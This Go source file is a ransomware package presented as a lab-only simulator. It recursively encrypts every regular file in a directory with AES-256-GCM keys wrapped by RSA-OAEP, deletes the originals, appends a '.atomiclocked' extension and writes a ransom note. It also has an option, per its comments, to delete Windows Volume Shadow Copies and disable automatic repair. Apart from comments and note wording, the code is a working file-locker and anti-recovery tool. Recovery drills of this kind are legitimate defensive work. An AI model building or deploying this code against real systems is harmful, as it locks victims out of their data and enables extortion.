// Package ransom implements a lab-only file encryptor: each regular file is
// encrypted with a random AES-256-GCM key that is wrapped with RSA-OAEP. The
// matching private key can restore every file. Intended solely for isolated
// lab VMs and recovery exercises.
package ransom

import (
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/binary"
	"encoding/hex"
	"encoding/pem"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"time"
)

const (
	// ContainerMagic prefixes every encrypted file.
	ContainerMagic = "ALRAN1"
	// DefaultExt is appended to encrypted file names.
	DefaultExt = ".atomiclocked"
	// NoteName is the ransom note written into the target directory.
	NoteName = "README_RECOVERY.txt"
	// DefaultMaxFileSize bounds per-file memory use (64 MiB).
	DefaultMaxFileSize = 64 << 20
)

// EncryptOptions configures EncryptDir.
type EncryptOptions struct {
	TargetDir string
	Ext       string
	NoteText  string
	SkipNames []string
	// DisableRecovery additionally removes Windows Volume Shadow Copies and
	// disables automatic repair (best-effort, Windows only; requires admin).
	DisableRecovery bool
	MaxFileSize     int64
}

// EncryptResult summarizes an encryption run.
type EncryptResult struct {
	TargetDir       string   `json:"target_dir"`
	Ext             string   `json:"ext"`
	NotePath        string   `json:"note_path,omitempty"`
	FilesEncrypted  int      `json:"files_encrypted"`
	FilesSkipped    int      `json:"files_skipped"`
	FilesFailed     int      `json:"files_failed"`
	BytesProcessed  int64    `json:"bytes_processed"`
	KeyFingerprint  string   `json:"key_fingerprint"`
	RecoveryActions []string `json:"recovery_actions,omitempty"`
	RecoveryErrors  []string `json:"recovery_errors,omitempty"`
}

// DecryptResult summarizes a recovery run.
type DecryptResult struct {
	TargetDir      string `json:"target_dir"`
	FilesDecrypted int    `json:"files_decrypted"`
	FilesFailed    int    `json:"files_failed"`
	BytesRestored  int64  `json:"bytes_restored"`
}

// GenerateKeyPair creates an RSA key pair for lab encryption.
func GenerateKeyPair(bits int) (*rsa.PrivateKey, error) {
	if bits == 0 {
		bits = 2048
	}
	if bits < 2048 {
		return nil, errors.New("ransom: RSA key must be at least 2048 bits")
	}
	return rsa.GenerateKey(rand.Reader, bits)
}

// EncodePrivateKeyPEM serializes a private key as PKCS#8 PEM.
func EncodePrivateKeyPEM(key *rsa.PrivateKey) ([]byte, error) {
	der, err := x509.MarshalPKCS8PrivateKey(key)
	if err != nil {
		return nil, err
	}
	return pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}), nil
}

// ParsePrivateKeyPEM parses PKCS#8 or PKCS#1 RSA private key PEM.
func ParsePrivateKeyPEM(data []byte) (*rsa.PrivateKey, error) {
	block, _ := pem.Decode(data)
	if block == nil {
		return nil, errors.New("ransom: no PEM block in private key")
	}
	if k, err := x509.ParsePKCS1PrivateKey(block.Bytes); err == nil {
		return k, nil
	}
	parsed, err := x509.ParsePKCS8PrivateKey(block.Bytes)
	if err != nil {
		return nil, fmt.Errorf("ransom: parse private key: %w", err)
	}
	k, ok := parsed.(*rsa.PrivateKey)
	if !ok {
		return nil, errors.New("ransom: private key is not RSA")
	}
	return k, nil
}

// EncodePublicKeyPEM serializes a public key as PKIX PEM.
func EncodePublicKeyPEM(pub *rsa.PublicKey) ([]byte, error) {
	der, err := x509.MarshalPKIXPublicKey(pub)
	if err != nil {
		return nil, err
	}
	return pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der}), nil
}

// ParsePublicKeyPEM parses a PKIX RSA public key PEM.
func ParsePublicKeyPEM(data []byte) (*rsa.PublicKey, error) {
	block, _ := pem.Decode(data)
	if block == nil {
		return nil, errors.New("ransom: no PEM block in public key")
	}
	parsed, err := x509.ParsePKIXPublicKey(block.Bytes)
	if err != nil {
		return nil, fmt.Errorf("ransom: parse public key: %w", err)
	}
	pub, ok := parsed.(*rsa.PublicKey)
	if !ok {
		return nil, errors.New("ransom: public key is not RSA")
	}
	return pub, nil
}

// KeyFingerprint returns the first 16 hex chars of SHA-256 over PKIX DER.
func KeyFingerprint(pub *rsa.PublicKey) string {
	der, err := x509.MarshalPKIXPublicKey(pub)
	if err != nil {
		return ""
	}
	sum := sha256.Sum256(der)
	return hex.EncodeToString(sum[:8])
}

func validateTargetDir(dir string) (string, error) {
	dir = strings.TrimSpace(dir)
	if dir == "" {
		return "", errors.New("ransom: target directory required")
	}
	abs, err := filepath.Abs(dir)
	if err != nil {
		return "", err
	}
	abs = filepath.Clean(abs)
	if filepath.Dir(abs) == abs {
		return "", errors.New("ransom: refusing to operate on a filesystem root")
	}
	fi, err := os.Stat(abs)
	if err != nil {
		return "", err
	}
	if !fi.IsDir() {
		return "", errors.New("ransom: target is not a directory")
	}
	return abs, nil
}

func normalizeExt(ext string) (string, error) {
	ext = strings.TrimSpace(ext)
	if ext == "" {
		ext = DefaultExt
	}
	if !strings.HasPrefix(ext, ".") || len(ext) < 2 || strings.ContainsAny(ext, `/\:`) {
		return "", errors.New("ransom: extension must look like .atomiclocked")
	}
	return ext, nil
}

// BuildNote renders the recovery note embedded with the lab instructions.
func BuildNote(ext, fingerprint, custom string) string {
	var b strings.Builder
	b.WriteString("================================================================\n")
	b.WriteString(" ATOMIC-LAB RANSOMWARE SIMULATION - DISPOSABLE LAB VM ONLY\n")
	b.WriteString("================================================================\n\n")
	b.WriteString("Every regular file below this directory was encrypted with\n")
	b.WriteString("AES-256-GCM using a unique random 256-bit key per file.\n")
	b.WriteString("Each file key is wrapped with RSA-2048-OAEP-SHA256.\n\n")
	fmt.Fprintf(&b, "Encrypted file extension : %s\n", ext)
	fmt.Fprintf(&b, "Recovery key fingerprint : %s\n", fingerprint)
	fmt.Fprintf(&b, "Created (UTC)            : %s\n\n", time.Now().UTC().Format(time.RFC3339))
	if strings.TrimSpace(custom) != "" {
		b.WriteString(strings.TrimSpace(custom))
		b.WriteString("\n\n")
	}
	b.WriteString("RECOVERY (lab operator):\n")
	b.WriteString("  1. The RSA private key was kept by the lab operator.\n")
	b.WriteString("  2. Run: ransom decrypt -dir <this directory> -key <private-key.pem>\n")
	b.WriteString("  3. Verify files were restored; this note is left in place.\n\n")
	b.WriteString("Files are NOT exfiltrated and no payment is involved: this is a\n")
	b.WriteString("contained encryption exercise.\n")
	return b.String()
}

func wrapKey(pub *rsa.PublicKey, fileKey []byte) ([]byte, error) {
	return rsa.EncryptOAEP(sha256.New(), rand.Reader, pub, fileKey, nil)
}

func unwrapKey(priv *rsa.PrivateKey, wrapped []byte) ([]byte, error) {
	return rsa.DecryptOAEP(sha256.New(), rand.Reader, priv, wrapped, nil)
}

// EncryptFile encrypts one file to path+ext and removes the original.
func EncryptFile(path, ext string, pub *rsa.PublicKey, mode os.FileMode, maxSize int64) (int64, error) {
	info, err := os.Stat(path)
	if err != nil {
		return 0, err
	}
	if !info.Mode().IsRegular() {
		return 0, errors.New("ransom: not a regular file")
	}
	if info.Size() > maxSize {
		return 0, fmt.Errorf("ransom: file exceeds %d byte limit", maxSize)
	}
	plain, err := os.ReadFile(path)
	if err != nil {
		return 0, err
	}
	fileKey := make([]byte, 32)
	if _, err := rand.Read(fileKey); err != nil {
		return 0, err
	}
	nonce := make([]byte, 12)
	if _, err := rand.Read(nonce); err != nil {
		return 0, err
	}
	wrapped, err := wrapKey(pub, fileKey)
	if err != nil {
		return 0, err
	}
	if len(wrapped) > 0xffff {
		return 0, errors.New("ransom: wrapped key too large")
	}
	block, err := aes.NewCipher(fileKey)
	if err != nil {
		return 0, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return 0, err
	}
	sealed := gcm.Seal(nil, nonce, plain, []byte(ContainerMagic))
	// Header: magic(6) | wrappedLen(2 BE) | mode(4 BE) | wrapped | nonce(12) | sealed
	out := make([]byte, 0, len(ContainerMagic)+2+4+len(wrapped)+len(nonce)+len(sealed))
	out = append(out, ContainerMagic...)
	var tmp2 [2]byte
	binary.BigEndian.PutUint16(tmp2[:], uint16(len(wrapped)))
	out = append(out, tmp2[:]...)
	var tmp4 [4]byte
	binary.BigEndian.PutUint32(tmp4[:], uint32(mode.Perm()))
	out = append(out, tmp4[:]...)
	out = append(out, wrapped...)
	out = append(out, nonce...)
	out = append(out, sealed...)

	dir := filepath.Dir(path)
	tmp, err := os.CreateTemp(dir, ".alrtmp-*")
	if err != nil {
		return 0, err
	}
	tmpName := tmp.Name()
	cleanup := true
	defer func() {
		if cleanup {
			_ = os.Remove(tmpName)
		}
	}()
	if _, err := tmp.Write(out); err != nil {
		tmp.Close()
		return 0, err
	}
	_ = tmp.Chmod(mode.Perm())
	if err := tmp.Sync(); err != nil {
		tmp.Close()
		return 0, err
	}
	if err := tmp.Close(); err != nil {
		return 0, err
	}
	if err := os.Rename(tmpName, path+ext); err != nil {
		return 0, err
	}
	cleanup = false
	if err := os.Remove(path); err != nil {
		return 0, err
	}
	return int64(len(plain)), nil
}

// DecryptFile restores path (ending in ext) to its original name.
func DecryptFile(path, ext string, priv *rsa.PrivateKey) (int64, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return 0, err
	}
	head := len(ContainerMagic) + 2 + 4
	if len(data) < head+12+16 || string(data[:len(ContainerMagic)]) != ContainerMagic {
		return 0, errors.New("ransom: not an Atomic-Lab encrypted file")
	}
	klen := int(binary.BigEndian.Uint16(data[len(ContainerMagic):]))
	mode := os.FileMode(binary.BigEndian.Uint32(data[len(ContainerMagic)+2 : head]))
	off := head
	if klen <= 0 || off+klen+12+16 > len(data) {
		return 0, errors.New("ransom: truncated container")
	}
	wrapped := data[off : off+klen]
	off += klen
	nonce := data[off : off+12]
	off += 12
	sealed := data[off:]
	fileKey, err := unwrapKey(priv, wrapped)
	if err != nil {
		return 0, fmt.Errorf("ransom: key unwrap failed (wrong private key?): %w", err)
	}
	block, err := aes.NewCipher(fileKey)
	if err != nil {
		return 0, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return 0, err
	}
	plain, err := gcm.Open(nil, nonce, sealed, []byte(ContainerMagic))
	if err != nil {
		return 0, errors.New("ransom: authentication failed (modified ciphertext)")
	}
	orig := strings.TrimSuffix(path, ext)
	if orig == path {
		return 0, errors.New("ransom: file does not end with expected extension")
	}
	dir := filepath.Dir(path)
	tmp, err := os.CreateTemp(dir, ".alrtmp-*")
	if err != nil {
		return 0, err
	}
	tmpName := tmp.Name()
	cleanup := true
	defer func() {
		if cleanup {
			_ = os.Remove(tmpName)
		}
	}()
	if _, err := tmp.Write(plain); err != nil {
		tmp.Close()
		return 0, err
	}
	if mode != 0 {
		_ = tmp.Chmod(mode.Perm())
	}
	if err := tmp.Close(); err != nil {
		return 0, err
	}
	if err := os.Rename(tmpName, orig); err != nil {
		return 0, err
	}
	cleanup = false
	if err := os.Remove(path); err != nil {
		return 0, err
	}
	return int64(len(plain)), nil
}

// EncryptDir encrypts every eligible regular file under opts.TargetDir and
// writes a recovery note.
func EncryptDir(ctx context.Context, opts EncryptOptions, pub *rsa.PublicKey) (EncryptResult, error) {
	dir, err := validateTargetDir(opts.TargetDir)
	if err != nil {
		return EncryptResult{}, err
	}
	if pub == nil {
		return EncryptResult{}, errors.New("ransom: public key required")
	}
	ext, err := normalizeExt(opts.Ext)
	if err != nil {
		return EncryptResult{}, err
	}
	maxSize := opts.MaxFileSize
	if maxSize <= 0 {
		maxSize = DefaultMaxFileSize
	}
	fp := KeyFingerprint(pub)
	res := EncryptResult{TargetDir: dir, Ext: ext, KeyFingerprint: fp}
	skip := map[string]bool{NoteName: true}
	for _, n := range opts.SkipNames {
		skip[n] = true
	}
	var firstErr error
	err = filepath.WalkDir(dir, func(path string, d fs.DirEntry, walkErr error) error {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if walkErr != nil {
			res.FilesFailed++
			if firstErr == nil {
				firstErr = walkErr
			}
			return nil
		}
		if d.IsDir() {
			return nil
		}
		name := d.Name()
		if !d.Type().IsRegular() || strings.HasSuffix(name, ext) || skip[name] || strings.HasPrefix(name, ".alrtmp-") {
			res.FilesSkipped++
			return nil
		}
		info, ierr := d.Info()
		if ierr != nil {
			res.FilesFailed++
			return nil
		}
		if info.Size() > maxSize {
			res.FilesSkipped++
			return nil
		}
		n, e := EncryptFile(path, ext, pub, info.Mode(), maxSize)
		if e != nil {
			res.FilesFailed++
			if firstErr == nil {
				firstErr = e
			}
			return nil
		}
		res.FilesEncrypted++
		res.BytesProcessed += n
		return nil
	})
	if err != nil {
		return res, err
	}
	notePath := filepath.Join(dir, NoteName)
	if err := os.WriteFile(notePath, []byte(BuildNote(ext, fp, opts.NoteText)), 0o644); err != nil {
		return res, err
	}
	res.NotePath = notePath
	if opts.DisableRecovery {
		actions, errs := disableRecoveryPlatform(ctx)
		res.RecoveryActions = actions
		res.RecoveryErrors = errs
	}
	if firstErr != nil {
		return res, fmt.Errorf("ransom: %d file(s) failed, first error: %w", res.FilesFailed, firstErr)
	}
	return res, nil
}

// DecryptDir restores all files ending in ext under dir using priv.
func DecryptDir(ctx context.Context, dir, ext string, priv *rsa.PrivateKey) (DecryptResult, error) {
	abs, err := validateTargetDir(dir)
	if err != nil {
		return DecryptResult{}, err
	}
	if priv == nil {
		return DecryptResult{}, errors.New("ransom: private key required")
	}
	ext, err = normalizeExt(ext)
	if err != nil {
		return DecryptResult{}, err
	}
	res := DecryptResult{TargetDir: abs}
	var firstErr error
	err = filepath.WalkDir(abs, func(path string, d fs.DirEntry, walkErr error) error {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if walkErr != nil || d.IsDir() || !d.Type().IsRegular() {
			return nil
		}
		if !strings.HasSuffix(d.Name(), ext) {
			return nil
		}
		n, e := DecryptFile(path, ext, priv)
		if e != nil {
			res.FilesFailed++
			if firstErr == nil {
				firstErr = e
			}
			return nil
		}
		res.FilesDecrypted++
		res.BytesRestored += n
		return nil
	})
	if err != nil {
		return res, err
	}
	if firstErr != nil {
		return res, fmt.Errorf("ransom: %d file(s) failed to decrypt, first error: %w", res.FilesFailed, firstErr)
	}
	return res, nil
}
